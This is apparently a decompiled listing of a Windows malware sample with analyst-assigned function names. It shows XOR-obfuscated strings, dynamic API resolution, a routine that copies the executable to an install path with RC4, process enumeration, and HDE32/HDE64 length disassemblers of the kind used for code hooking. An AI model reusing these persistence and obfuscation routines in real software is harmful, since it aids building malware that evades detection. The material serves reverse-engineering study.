bool BuildTempPath(void)

{
  undefined4 uVar1;
  ushort *puVar2;
  int iVar3;
  
  (*pGetTempPathW)(0x104);
  uVar1 = (*pGetProcessHeap)(8,0xe);
  puVar2 = (ushort *)(*pHeapAlloc)(uVar1);
  if (puVar2 == (ushort *)0x0) {
    puVar2 = (ushort *)0x0;
  }
  else {
    *puVar2 = (ushort)(g_enc_fmtTempPath ^ g_xorKey21);
    puVar2[1] = (ushort)(DAT_004064d5 ^ DAT_0040643d);
    puVar2[2] = (ushort)(DAT_004064d6 ^ DAT_0040643e);
    puVar2[3] = (ushort)(DAT_004064d7 ^ DAT_0040643f);
    puVar2[4] = (ushort)(DAT_004064d8 ^ DAT_00406440);
    puVar2[5] = (ushort)(DAT_004064d9 ^ DAT_00406441);
  }
  iVar3 = (*p_snwprintf)();
  uVar1 = (*pGetProcessHeap)(0,puVar2);
  (*pHeapFree)(uVar1);
  return 0 < iVar3;
}



void Install(void)

{
  bool bVar1;
  undefined3 extraout_var;
  int iVar2;
  undefined3 extraout_var_00;
  ushort auStack_624 [2];
  undefined1 *puStack_620;
  undefined4 uStack_61c;
  undefined1 local_618 [1560];
  
  uStack_61c = 0x402ee2;
  bVar1 = BuildInstallPath();
  puStack_620 = local_618;
  if (CONCAT31(extraout_var,bVar1) != 0) {
    uStack_61c = 0x104;
    auStack_624[0] = 0;
    auStack_624[1] = 0;
    iVar2 = (*pGetModuleFileNameW)();
    if (iVar2 != 0) {
      iVar2 = WcsICmp(auStack_624);
      if (iVar2 != 0) {
        bVar1 = BuildTempPath();
        if (CONCAT31(extraout_var_00,bVar1) != 0) {
          CopyFileRc4();
        }
      }
    }
  }
  return;
}



int __cdecl WcsICmp(ushort *param_1)

{
  ushort *puVar1;
  ushort uVar2;
  ushort *in_EAX;
  int iVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  
  if ((in_EAX == (ushort *)0x0) || (param_1 == (ushort *)0x0)) {
    return -1;
  }
  iVar3 = (*pwcslen)();
  iVar4 = (*pwcslen)(param_1);
  if (iVar3 != iVar4) {
    return -1;
  }
  puVar1 = in_EAX + iVar3;
  while( true ) {
    if (puVar1 <= in_EAX) {
      return 0;
    }
    uVar2 = *in_EAX;
    if ((uVar2 < 0x41) || (0x5a < uVar2)) {
      uVar5 = (uint)uVar2;
    }
    else {
      uVar5 = uVar2 + 0x20;
    }
    uVar2 = *param_1;
    if ((uVar2 < 0x41) || (0x5a < uVar2)) {
      uVar6 = (uint)uVar2;
    }
    else {
      uVar6 = uVar2 + 0x20;
    }
    if (uVar5 - uVar6 != 0) break;
    in_EAX = in_EAX + 1;
    param_1 = param_1 + 1;
  }
  return uVar5 - uVar6;
}



int GetProcessList(void)

{
  int iVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 uStack_14;
  undefined4 *puStack_10;
  undefined4 local_4;
  
  puStack_10 = &local_4;
  iVar3 = 0;
  uStack_14 = 0;
  local_4 = 0;
  iVar1 = (*pNtQuerySystemInformation)(5,0);
  while (iVar1 == -0x3ffffffc) {
    uVar2 = (*pGetProcessHeap)(0,iVar3);
    (*pHeapFree)(uVar2);
    uVar2 = (*pGetProcessHeap)(8,iVar3);
    iVar3 = (*pHeapAlloc)(uVar2);
    if (iVar3 == 0) break;
    iVar1 = (*pNtQuerySystemInformation)(5,iVar3,uStack_14,&uStack_14);
  }
  if (iVar1 < 0) {
    uVar2 = (*pGetProcessHeap)(0,iVar3);
    (*pHeapFree)(uVar2);
    return 0;
  }
  return iVar3;
}



void X64Stub1(void)

{
  return;
}



void X64Stub2(void)

{
  return;
}



void X64Stub3(void)

{
  return;
}



// WARNING: Removing unreachable block (ram,0x004032fa)

byte __cdecl Hde32Disasm(ushort *param_1)

{
  byte bVar1;
  undefined2 uVar2;
  ushort uVar3;
  undefined4 uVar4;
  byte *in_EAX;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  uint uVar8;
  ushort *puVar9;
  char cVar10;
  byte bVar11;
  uint uVar12;
  byte *pbVar13;
  byte *pbVar14;
  bool bVar15;
  byte local_10;
  byte local_f;
  byte local_d;
  byte local_c;
  ushort *local_8;
  undefined *local_4;
  
  local_10 = 0;
  local_4 = &DAT_00406218;
  local_c = 0;
  *in_EAX = 0;
  cVar10 = '\x10';
  local_8 = param_1;
  do {
    puVar9 = local_8;
    bVar7 = (byte)*puVar9;
    local_8 = (ushort *)((int)puVar9 + 1);
    switch(bVar7) {
    case 0x26:
    case 0x2e:
    case 0x36:
    case 0x3e:
    case 100:
    case 0x65:
      in_EAX[3] = bVar7;
      local_10 = local_10 | 0x40;
      break;
    default:
      goto switchD_00403258_caseD_27;
    case 0x66:
      in_EAX[4] = bVar7;
      local_10 = local_10 | 8;
      break;
    case 0x67:
      in_EAX[5] = bVar7;
      local_10 = local_10 | 0x10;
      break;
    case 0xf0:
      in_EAX[2] = bVar7;
      local_10 = local_10 | 0x20;
      break;
    case 0xf2:
      in_EAX[1] = bVar7;
      local_10 = local_10 | 2;
      break;
    case 0xf3:
      in_EAX[1] = bVar7;
      local_10 = local_10 | 4;
    }
    cVar10 = cVar10 + -1;
  } while (cVar10 != '\0');
switchD_00403258_caseD_27:
  if (local_10 == 0) {
    local_10 = 1;
  }
  *(uint *)(in_EAX + 0x25) = (uint)local_10 << 0x17;
  in_EAX[6] = bVar7;
  if (bVar7 == 0xf) {
    bVar7 = *(byte *)local_8;
    local_8 = puVar9 + 1;
    in_EAX[7] = bVar7;
    local_4 = &DAT_00406262;
  }
  else if ((byte)(bVar7 + 0x60) < 4) {
    if ((local_10 & 0x10) == 0) {
      local_10 = local_10 & 0xf7;
    }
    else {
      local_10 = local_10 | 8;
    }
  }
  uVar12 = (uint)bVar7;
  local_f = local_4[(uint)(byte)local_4[bVar7 >> 2] + (uVar12 & 0x80000003)];
  if (local_f == 0xff) {
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x3000;
    local_f = 0;
    if ((uVar12 & 0xfffffffd) == 0x24) {
      local_f = 1;
    }
  }
  cVar10 = '\0';
  if ((char)local_f < '\0') {
    uVar8 = (uint)local_f;
    local_f = (byte)*(undefined2 *)(local_4 + (uVar8 & 0x7f));
    cVar10 = (char)((ushort)*(undefined2 *)(local_4 + (uVar8 & 0x7f)) >> 8);
  }
  bVar1 = in_EAX[7];
  if ((bVar1 != 0) &&
     ((s_____AI____LB________ODS___DWC____00406365
       [(uVar12 & 0x80000003) + (uint)(byte)s_____AI____LB________ODS___DWC____00406365[bVar7 >> 2]]
      & local_10) != 0)) {
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x3000;
  }
  if ((local_f & 1) == 0) {
    if ((local_10 & 0x20) != 0) {
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x9000;
    }
  }
  else {
    bVar5 = (byte)*local_8;
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 1;
    local_d = bVar5 >> 6;
    in_EAX[9] = local_d;
    in_EAX[8] = bVar5;
    bVar11 = bVar5 & 7;
    bVar5 = bVar5 >> 3 & 7;
    in_EAX[0xb] = bVar11;
    in_EAX[10] = bVar5;
    if ((cVar10 != '\0') && ((char)(cVar10 << bVar5) < '\0')) {
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x3000;
    }
    if ((bVar1 == 0) && ((byte)(bVar7 + 0x27) < 7)) {
      if (local_d == 3) {
        cVar10 = (&DAT_0040632d)[(uint)(byte)(bVar7 + 0x27) * 8 + (uint)bVar5];
        bVar6 = bVar11;
      }
      else {
        cVar10 = (&DAT_00406326)[(byte)(bVar7 + 0x27)];
        bVar6 = bVar5;
      }
      if ((char)(cVar10 << bVar6) < '\0') {
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x3000;
      }
    }
    if ((local_10 & 0x20) != 0) {
      if (local_d == 3) {
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x9000;
      }
      else {
        if (bVar1 == 0) {
          pbVar13 = &DAT_004063d7;
          pbVar14 = &DAT_004063ef;
          bVar6 = bVar7 & 0xfe;
        }
        else {
          pbVar13 = &DAT_004063ef;
          pbVar14 = &DAT_00406401;
          bVar6 = bVar7;
        }
        do {
          if (*pbVar13 == bVar6) {
            if ((char)(pbVar13[1] << bVar5) < '\0') {
              *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x9000;
            }
            goto LAB_00403430;
          }
          pbVar13 = pbVar13 + 2;
        } while (pbVar13 != pbVar14);
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x9000;
      }
    }
LAB_00403430:
    if (bVar1 == 0) {
      if (uVar12 != 0x8c) {
        if (uVar12 != 0x8e) goto switchD_00403448_default;
        if (bVar5 == 1) goto switchD_0040354c_caseD_c5;
      }
      if (5 < bVar5) goto switchD_0040354c_caseD_c5;
    }
    else {
      switch(uVar12) {
      case 0x20:
      case 0x22:
        local_d = 3;
        if ((4 < bVar5) || (bVar5 == 1)) {
switchD_0040354c_caseD_c5:
          *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x11000;
        }
        break;
      case 0x21:
      case 0x23:
        local_d = 3;
        if ((bVar5 == 4) || (bVar5 == 5)) goto switchD_0040354c_caseD_c5;
        break;
      default:
switchD_00403448_default:
        if (local_d == 3) {
          if (bVar1 == 0) {
            pbVar13 = &DAT_00406401;
            pbVar14 = &DAT_00406410;
          }
          else {
            pbVar13 = &DAT_00406410;
            pbVar14 = &DAT_0040643a;
          }
          do {
            if (*pbVar13 == bVar7) {
              if (((pbVar13[1] & local_10) != 0) && (-1 < (char)(pbVar13[2] << bVar5)))
              goto switchD_0040354c_caseD_c5;
              break;
            }
            pbVar13 = pbVar13 + 3;
          } while (pbVar13 != pbVar14);
        }
        else if (bVar1 != 0) {
          switch(bVar7) {
          case 0x50:
          case 0xd7:
          case 0xf7:
            bVar1 = local_10 & 9;
            break;
          default:
            goto switchD_0040354c_caseD_51;
          case 0xc5:
            goto switchD_0040354c_caseD_c5;
          case 0xd6:
            bVar1 = local_10 & 6;
          }
          if (bVar1 != 0) goto switchD_0040354c_caseD_c5;
        }
      }
    }
switchD_0040354c_caseD_51:
    bVar1 = *(byte *)((int)local_8 + 1);
    puVar9 = local_8 + 1;
    if (bVar5 < 2) {
      if (bVar7 == 0xf6) {
        local_f = local_f | 2;
      }
      else if (bVar7 == 0xf7) {
        local_f = local_f | 0x10;
      }
    }
    if (local_d == 0) {
      if ((local_10 & 0x10) == 0) {
        bVar15 = bVar11 == 5;
LAB_004035df:
        if (bVar15) {
          local_c = 4;
        }
      }
      else if (bVar11 == 6) {
        local_c = 2;
      }
    }
    else if (local_d == 1) {
      local_c = 1;
    }
    else if (local_d == 2) {
      bVar15 = (local_10 & 0x10) == 0;
      local_c = 2;
      goto LAB_004035df;
    }
    if (((local_d != 3) && (bVar11 == 4)) && ((local_10 & 0x10) == 0)) {
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 2;
      in_EAX[0xd] = bVar1 >> 6;
      in_EAX[0xc] = bVar1;
      puVar9 = (ushort *)((int)local_8 + 3);
      in_EAX[0xe] = bVar1 >> 3 & 7;
      in_EAX[0xf] = bVar1 & 7;
      if (((bVar1 & 7) == 5) && ((local_d & 1) == 0)) {
        local_c = 4;
      }
    }
    uVar12 = (uint)local_c;
    pbVar13 = (byte *)((int)puVar9 + -1);
    if (uVar12 == 1) {
      bVar7 = *pbVar13;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x20;
      in_EAX[0x17] = bVar7;
LAB_0040367c:
      local_8 = (ushort *)(pbVar13 + uVar12);
    }
    else if (uVar12 == 2) {
      uVar2 = *(undefined2 *)pbVar13;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x40;
      *(undefined2 *)(in_EAX + 0x18) = uVar2;
      local_8 = (ushort *)((int)puVar9 + 1);
    }
    else {
      if (uVar12 != 4) goto LAB_0040367c;
      uVar4 = *(undefined4 *)pbVar13;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x80;
      *(undefined4 *)(in_EAX + 0x1a) = uVar4;
      local_8 = (ushort *)((int)puVar9 + 3);
    }
  }
  if ((local_f & 0x10) == 0) {
LAB_004036e4:
    if ((local_f & 4) != 0) {
      uVar12 = *(uint *)(in_EAX + 0x25);
      if ((uVar12 & 8) == 0) {
        *(uint *)(in_EAX + 0x25) = uVar12 | 8;
        *(ushort *)(in_EAX + 0x11) = *local_8;
      }
      else {
        *(uint *)(in_EAX + 0x25) = uVar12 | 0x800;
        *(uint *)(in_EAX + 0x13) = (uint)*local_8;
      }
      local_8 = local_8 + 1;
    }
    if ((local_f & 2) != 0) {
      uVar3 = *local_8;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 4;
      in_EAX[0x10] = (byte)uVar3;
      local_8 = (ushort *)((int)local_8 + 1);
    }
    if ((local_f & 0x40) == 0) {
      if ((local_f & 0x20) != 0) {
        uVar3 = *local_8;
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x100;
        in_EAX[0x1e] = (byte)uVar3;
        local_8 = (ushort *)((int)local_8 + 1);
      }
      goto LAB_00403749;
    }
  }
  else {
    if ((local_f & 0x40) == 0) {
      if ((local_10 & 8) == 0) {
        uVar4 = *(undefined4 *)local_8;
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x10;
        *(undefined4 *)(in_EAX + 0x13) = uVar4;
        local_8 = local_8 + 2;
      }
      else {
        uVar3 = *local_8;
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 8;
        *(ushort *)(in_EAX + 0x11) = uVar3;
        local_8 = local_8 + 1;
      }
      goto LAB_004036e4;
    }
    if ((local_10 & 8) != 0) {
      uVar3 = *local_8;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x200;
      *(ushort *)(in_EAX + 0x1f) = uVar3;
      local_8 = local_8 + 1;
      goto LAB_00403749;
    }
  }
  uVar4 = *(undefined4 *)local_8;
  *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x400;
  *(undefined4 *)(in_EAX + 0x21) = uVar4;
  local_8 = local_8 + 2;
LAB_00403749:
  bVar7 = (char)local_8 - (char)param_1;
  *in_EAX = bVar7;
  if (0xf < bVar7) {
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x5000;
    *in_EAX = 0xf;
  }
  return *in_EAX;
}



// WARNING: Removing unreachable block (ram,0x00403a6f)
// WARNING: Removing unreachable block (ram,0x00403ae0)

byte __cdecl Hde64Disasm(byte *param_1)

{
  undefined2 uVar1;
  undefined4 uVar2;
  byte *in_EAX;
  byte bVar3;
  byte bVar4;
  char cVar5;
  uint uVar6;
  byte bVar7;
  byte *pbVar8;
  uint uVar9;
  byte *pbVar10;
  undefined *puVar11;
  byte *pbVar12;
  bool bVar13;
  byte local_c;
  byte local_b;
  byte local_9;
  byte local_8;
  byte local_7;
  char local_6;
  char local_5;
  
  local_c = 0;
  puVar11 = &DAT_00406000;
  local_7 = 0;
  local_5 = '\0';
  *in_EAX = 0;
  local_6 = '\x10';
  pbVar8 = param_1;
  do {
    pbVar10 = pbVar8;
    local_8 = *pbVar10;
    pbVar8 = pbVar10 + 1;
    switch(local_8) {
    case 0x26:
    case 0x2e:
    case 0x36:
    case 0x3e:
    case 100:
    case 0x65:
      local_c = local_c | 0x40;
      in_EAX[3] = local_8;
      break;
    default:
      goto switchD_0040395f_caseD_27;
    case 0x66:
      local_c = local_c | 8;
      in_EAX[4] = local_8;
      break;
    case 0x67:
      local_c = local_c | 0x10;
      in_EAX[5] = local_8;
      break;
    case 0xf0:
      local_c = local_c | 0x20;
      in_EAX[2] = local_8;
      break;
    case 0xf2:
      local_c = local_c | 2;
      in_EAX[1] = local_8;
      break;
    case 0xf3:
      local_c = local_c | 4;
      in_EAX[1] = local_8;
    }
    local_6 = local_6 + -1;
  } while (local_6 != '\0');
switchD_0040395f_caseD_27:
  if (local_c == 0) {
    local_c = 1;
  }
  *(uint *)(in_EAX + 0x25) = (uint)local_c << 0x17;
  if ((local_8 & 0xf0) == 0x40) {
    bVar4 = local_8 >> 3 & 1;
    *(uint *)(in_EAX + 0x25) = (uint)local_c << 0x17 | 0x40000000;
    in_EAX[7] = bVar4;
    if ((bVar4 != 0) && ((*pbVar8 & 0xf8) == 0xb8)) {
      local_5 = '\x01';
    }
    in_EAX[8] = local_8 >> 2 & 1;
    bVar4 = local_8 >> 1;
    in_EAX[10] = local_8 & 1;
    local_8 = *pbVar8;
    in_EAX[9] = bVar4 & 1;
    pbVar8 = pbVar10 + 2;
    if ((local_8 & 0xf0) != 0x40) goto LAB_00403a1b;
LAB_00403a82:
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x3000;
    uVar9 = (uint)local_8;
    local_b = 0;
    if ((uVar9 & 0xfffffffd) == 0x24) {
      local_b = 1;
    }
  }
  else {
LAB_00403a1b:
    in_EAX[0xb] = local_8;
    if (local_8 == 0xf) {
      local_8 = *pbVar8;
      in_EAX[0xc] = local_8;
      pbVar8 = pbVar8 + 1;
      puVar11 = &DAT_0040604a;
    }
    else if ((byte)(local_8 + 0x60) < 4) {
      local_5 = local_5 + '\x01';
      if ((local_c & 0x10) == 0) {
        local_c = local_c & 0xf7;
      }
      else {
        local_c = local_c | 8;
      }
    }
    uVar9 = (uint)local_8;
    local_b = puVar11[(uVar9 & 0x80000003) + (uint)(byte)puVar11[local_8 >> 2]];
    if (local_b == 0xff) goto LAB_00403a82;
  }
  cVar5 = '\0';
  if ((local_b & 0x80) != 0) {
    uVar6 = (uint)local_b;
    local_b = (byte)*(undefined2 *)(puVar11 + (uVar6 & 0x7f));
    cVar5 = (char)((ushort)*(undefined2 *)(puVar11 + (uVar6 & 0x7f)) >> 8);
  }
  if ((in_EAX[0xc] != 0) &&
     ((s_____AI____LB________ODS___DWC____0040613c
       [(uVar9 & 0x80000003) + (uint)(byte)s_____AI____LB________ODS___DWC____0040613c[uVar9 >> 2]]
      & local_c) != 0)) {
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x3000;
  }
  if ((local_b & 1) == 0) {
    if ((local_c & 0x20) != 0) {
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x9000;
    }
  }
  else {
    bVar4 = *pbVar8;
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 1;
    local_9 = bVar4 >> 6;
    in_EAX[0xe] = local_9;
    in_EAX[0xd] = bVar4;
    bVar7 = bVar4 & 7;
    bVar4 = bVar4 >> 3 & 7;
    in_EAX[0x10] = bVar7;
    in_EAX[0xf] = bVar4;
    if ((cVar5 != '\0') && ((char)(cVar5 << bVar4) < '\0')) {
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x3000;
    }
    if ((in_EAX[0xc] == 0) && ((byte)(local_8 + 0x27) < 7)) {
      if (local_9 == 3) {
        cVar5 = (&DAT_00406104)[(uint)(byte)(local_8 + 0x27) * 8 + (uint)bVar4];
        bVar3 = bVar7;
      }
      else {
        cVar5 = (&DAT_004060fd)[(byte)(local_8 + 0x27)];
        bVar3 = bVar4;
      }
      if ((char)(cVar5 << bVar3) < '\0') {
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x3000;
      }
    }
    if ((local_c & 0x20) != 0) {
      if (local_9 != 3) {
        if (in_EAX[0xc] == 0) {
          pbVar10 = &DAT_004061ae;
          pbVar12 = &DAT_004061c6;
          bVar3 = local_8 & 0xfe;
        }
        else {
          pbVar10 = &DAT_004061c6;
          pbVar12 = &DAT_004061d8;
          bVar3 = local_8;
        }
        do {
          if (*pbVar10 == bVar3) {
            if (-1 < (char)(pbVar10[1] << bVar4)) goto LAB_00403bf6;
            break;
          }
          pbVar10 = pbVar10 + 2;
        } while (pbVar10 != pbVar12);
      }
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x9000;
    }
LAB_00403bf6:
    bVar3 = in_EAX[0xc];
    if (bVar3 == 0) {
      if (uVar9 != 0x8c) {
        if (uVar9 != 0x8e) goto switchD_00403c05_default;
        if (bVar4 == 1) goto switchD_00403cc2_caseD_c5;
      }
      if (5 < bVar4) goto switchD_00403cc2_caseD_c5;
    }
    else {
      switch(uVar9) {
      case 0x20:
      case 0x22:
        local_9 = 3;
        if ((4 < bVar4) || (bVar4 == 1)) {
switchD_00403cc2_caseD_c5:
          *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x11000;
        }
        break;
      case 0x21:
      case 0x23:
        local_9 = 3;
        if ((bVar4 == 4) || (bVar4 == 5)) goto switchD_00403cc2_caseD_c5;
        break;
      default:
switchD_00403c05_default:
        if (local_9 == 3) {
          if (bVar3 == 0) {
            pbVar10 = &DAT_004061d8;
            pbVar12 = &DAT_004061e7;
          }
          else {
            pbVar10 = &DAT_004061e7;
            pbVar12 = &DAT_00406211;
          }
          do {
            if (*pbVar10 == local_8) {
              if (((pbVar10[1] & local_c) != 0) && (-1 < (char)(pbVar10[2] << bVar4)))
              goto switchD_00403cc2_caseD_c5;
              break;
            }
            pbVar10 = pbVar10 + 3;
          } while (pbVar10 != pbVar12);
        }
        else if (bVar3 != 0) {
          switch(uVar9) {
          case 0x50:
          case 0xd7:
          case 0xf7:
            bVar3 = local_c & 9;
            break;
          default:
            goto switchD_00403cc2_caseD_51;
          case 0xc5:
            goto switchD_00403cc2_caseD_c5;
          case 0xd6:
            bVar3 = local_c & 6;
          }
          if (bVar3 != 0) goto switchD_00403cc2_caseD_c5;
        }
      }
    }
switchD_00403cc2_caseD_51:
    bVar3 = pbVar8[1];
    pbVar10 = pbVar8 + 2;
    if (bVar4 < 2) {
      if (local_8 == 0xf6) {
        local_b = local_b | 2;
      }
      else if (local_8 == 0xf7) {
        local_b = local_b | 0x10;
      }
    }
    if (local_9 == 0) {
      if ((local_c & 0x10) == 0) {
        bVar13 = bVar7 == 5;
LAB_00403d60:
        if (bVar13) {
          local_7 = 4;
        }
      }
      else if (bVar7 == 6) {
        local_7 = 2;
      }
    }
    else if (local_9 == 1) {
      local_7 = 1;
    }
    else if (local_9 == 2) {
      bVar13 = (local_c & 0x10) == 0;
      local_7 = 2;
      goto LAB_00403d60;
    }
    if ((local_9 == 3) || (bVar7 != 4)) {
LAB_00403da4:
      bVar4 = local_7;
    }
    else {
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 2;
      in_EAX[0x12] = bVar3 >> 6;
      in_EAX[0x11] = bVar3;
      pbVar10 = pbVar8 + 3;
      in_EAX[0x13] = bVar3 >> 3 & 7;
      in_EAX[0x14] = bVar3 & 7;
      if (((bVar3 & 7) != 5) || (bVar4 = 4, (local_9 & 1) != 0)) goto LAB_00403da4;
    }
    uVar9 = (uint)bVar4;
    pbVar8 = pbVar10 + -1;
    if (uVar9 == 1) {
      bVar4 = *pbVar8;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x40;
      in_EAX[0x1d] = bVar4;
LAB_00403df0:
      pbVar8 = pbVar8 + uVar9;
    }
    else if (uVar9 == 2) {
      uVar1 = *(undefined2 *)pbVar8;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x80;
      *(undefined2 *)(in_EAX + 0x1d) = uVar1;
      pbVar8 = pbVar10 + 1;
    }
    else {
      if (uVar9 != 4) goto LAB_00403df0;
      uVar2 = *(undefined4 *)pbVar8;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x100;
      *(undefined4 *)(in_EAX + 0x1d) = uVar2;
      pbVar8 = pbVar10 + 3;
    }
  }
  if ((local_b & 0x10) == 0) goto LAB_00403e5c;
  if ((local_b & 0x40) == 0) {
    if (local_5 == '\0') {
      if ((local_c & 8) == 0) {
        uVar2 = *(undefined4 *)pbVar8;
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x10;
        *(undefined4 *)(in_EAX + 0x15) = uVar2;
        pbVar8 = pbVar8 + 4;
        goto LAB_00403e5c;
      }
LAB_00403e61:
      uVar1 = *(undefined2 *)pbVar8;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 8;
      *(undefined2 *)(in_EAX + 0x15) = uVar1;
      pbVar8 = pbVar8 + 2;
    }
    else {
      uVar2 = *(undefined4 *)pbVar8;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x20;
      *(undefined4 *)(in_EAX + 0x15) = uVar2;
      *(undefined4 *)(in_EAX + 0x19) = *(undefined4 *)(pbVar8 + 4);
      pbVar8 = pbVar8 + 8;
LAB_00403e5c:
      if ((local_b & 4) != 0) goto LAB_00403e61;
    }
    if ((local_b & 2) != 0) {
      bVar4 = *pbVar8;
      *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 4;
      in_EAX[0x15] = bVar4;
      pbVar8 = pbVar8 + 1;
    }
    if ((local_b & 0x40) == 0) {
      if ((local_b & 0x20) != 0) {
        bVar4 = *pbVar8;
        *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x200;
        in_EAX[0x21] = bVar4;
        pbVar8 = pbVar8 + 1;
      }
      goto LAB_00403ea6;
    }
  }
  else if ((local_c & 8) != 0) {
    uVar1 = *(undefined2 *)pbVar8;
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x400;
    *(undefined2 *)(in_EAX + 0x21) = uVar1;
    pbVar8 = pbVar8 + 2;
    goto LAB_00403ea6;
  }
  uVar2 = *(undefined4 *)pbVar8;
  *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x800;
  *(undefined4 *)(in_EAX + 0x21) = uVar2;
  pbVar8 = pbVar8 + 4;
LAB_00403ea6:
  bVar4 = (char)pbVar8 - (char)param_1;
  *in_EAX = bVar4;
  if (0xf < bVar4) {
    *(uint *)(in_EAX + 0x25) = *(uint *)(in_EAX + 0x25) | 0x5000;
    *in_EAX = 0xf;
  }
  return *in_EAX;
}


